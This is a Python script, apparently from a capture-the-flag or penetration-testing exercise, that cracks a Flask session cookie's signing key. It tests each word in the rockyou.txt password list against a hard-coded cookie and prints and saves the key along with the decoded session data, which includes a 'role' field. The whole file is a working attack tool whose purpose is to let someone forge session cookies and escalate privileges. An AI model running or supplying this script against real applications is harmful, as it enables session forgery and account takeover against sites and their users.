import sys
from flask.json.tag import TaggedJSONSerializer
from itsdangerous import URLSafeTimedSerializer, BadSignature

cookie_str = "eyJyb2xlIjoiYnV5ZXIiLCJ1c2VyIjoiYl92ZG10d3AifQ.apkwIw.b3yzo3Fe3YV5J39yQ9I_4XBXlgE"

wordlist = "/usr/share/wordlists/rockyou.txt"

print("[*] Cracking Flask secret key using rockyou.txt...")

count = 0
with open(wordlist, "r", encoding="latin-1") as f:
    for line in f:
        k = line.strip()
        count += 1
        if count % 500000 == 0:
            print(f"[*] Tested {count} keys...")
        try:
            s = URLSafeTimedSerializer(
                secret_key=k,
                salt='cookie-session',
                serializer=TaggedJSONSerializer(),
                signer_kwargs={'key_derivation': 'hmac', 'digest_method': 'sha1'}
            )
            data = s.loads(cookie_str)
            print(f"\n[+] SUCCESS! Secret key: {repr(k)}")
            print(f"[+] Decoded session data: {data}")
            with open("secret_key.txt", "w") as out:
                out.write(k)
            break
        except BadSignature:
            pass
        except Exception:
            pass
